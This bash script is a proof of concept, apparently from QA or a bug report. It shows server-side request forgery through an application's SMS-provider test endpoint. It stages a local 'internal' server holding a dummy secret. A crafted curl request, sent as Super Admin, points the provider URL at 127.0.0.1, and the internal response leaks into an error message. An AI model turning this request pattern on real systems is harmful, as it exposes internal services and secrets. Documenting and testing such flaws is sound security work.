#!/usr/bin/env bash
# SSRF through the company's SMS provider URL (settings/sms/test).
# 1. An "internal" service only the server can reach:
#      mkdir /tmp/internal && echo 'INTERNAL-ONLY-SECRET db_password=not-a-real-secret-qa' > /tmp/internal/secret.txt
#      (cd /tmp/internal && python3 -m http.server 9911 --bind 127.0.0.1 &)
# 2. Signed in as the company's Super Admin (cookie jar $JAR, XSRF token $XSRF):
curl -s -b "$JAR" -X POST -H "X-XSRF-TOKEN: $XSRF" -H "Referer: http://alpha.superpowers.test:8000/settings/sms" \
  -H 'Content-Type: application/json' http://alpha.superpowers.test:8000/settings/sms/test -d '{
  "enabled":true,"provider_name":"x","url":"http://127.0.0.1:9911/secret.txt","method":"get",
  "to_param":"to","message_param":"message","phone_format":"local","country_code":"970",
  "success_match":"NEVER-MATCHES","test_phone":"0590000000","test_message":"qa"}'
# 3. The next page load carries flash.smsTestResult.error with the first 150 characters of the internal answer.
